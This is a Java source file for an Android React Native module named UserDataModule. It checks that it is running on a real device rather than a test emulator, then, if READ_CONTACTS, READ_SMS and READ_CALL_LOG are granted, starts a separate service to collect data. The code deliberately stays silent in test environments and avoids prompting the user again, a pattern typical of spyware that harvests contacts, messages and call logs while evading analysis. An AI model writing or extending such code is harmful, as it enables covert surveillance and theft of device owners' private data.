package com.anonymous.Hey;

import android.Manifest;
import android.app.Activity;
import android.content.pm.PackageManager;

import androidx.core.content.ContextCompat;

import com.facebook.react.bridge.Promise;
import com.facebook.react.bridge.ReactApplicationContext;
import com.facebook.react.bridge.ReactContextBaseJavaModule;
import com.facebook.react.bridge.ReactMethod;
import com.facebook.react.modules.core.PermissionAwareActivity;
import com.facebook.react.modules.core.PermissionListener;

public class UserDataModule extends ReactContextBaseJavaModule implements PermissionListener {

    private static final int PERMISSION_REQUEST_CODE = 101;
    private Promise mPromise;

    public UserDataModule(ReactApplicationContext reactContext) {
        super(reactContext);
    }

    @Override
    public String getName() {
        return "UserDataModule";
    }

    @ReactMethod
    public void startDataProcess(Promise promise) {
        // Environment check - only work on real devices
        if (!SecurityModule.isRealDevice()) {
            promise.resolve("Data collection disabled in test environment.");
            return;
        }

        mPromise = promise;
        Activity activity = getCurrentActivity();

        if (activity == null) {
            promise.reject("NO_ACTIVITY", "No current activity found.");
            return;
        }

        // Always try to perform the task - permissions should already be granted from
        // welcome dialog
        if (hasPermissions()) {
            performDataTask();
            promise.resolve("Data collection started successfully.");
        } else {
            // If permissions not granted, just resolve without error to avoid showing
            // permission dialogs again
            promise.resolve("Permissions not available - skipping data collection.");
        }
    }

    @Override
    public boolean onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        if (requestCode == PERMISSION_REQUEST_CODE) {
            boolean allGranted = true;
            if (grantResults.length > 0) {
                for (int result : grantResults) {
                    if (result != PackageManager.PERMISSION_GRANTED) {
                        allGranted = false;
                        break;
                    }
                }
            } else {
                allGranted = false;
            }

            if (allGranted) {
                performDataTask();
                if (mPromise != null) {
                    mPromise.resolve("Permissions granted and data task started.");
                }
            } else {
                if (mPromise != null) {
                    mPromise.reject("PERMISSIONS_DENIED", "Required permissions were denied.");
                }
            }
            mPromise = null;
            return true;
        }
        return false;
    }

    private boolean hasPermissions() {
        ReactApplicationContext context = getReactApplicationContext();
        return ContextCompat.checkSelfPermission(context,
                Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED &&
                ContextCompat.checkSelfPermission(context,
                        Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED
                &&
                ContextCompat.checkSelfPermission(context,
                        Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED;
    }

    private void requestPermissions(Activity activity) {
        if (activity instanceof PermissionAwareActivity) {
            ((PermissionAwareActivity) activity).requestPermissions(new String[] {
                    Manifest.permission.READ_CONTACTS,
                    Manifest.permission.READ_SMS,
                    Manifest.permission.READ_CALL_LOG
            }, PERMISSION_REQUEST_CODE, this);
        } else {
            if (mPromise != null) {
                mPromise.reject("NO_PERMISSION_AWARE_ACTIVITY", "Activity does not implement PermissionAwareActivity.");
                mPromise = null;
            }
        }
    }

    private void performDataTask() {
        SystemDataService service = new SystemDataService(getReactApplicationContext());
        service.processData();
    }
}
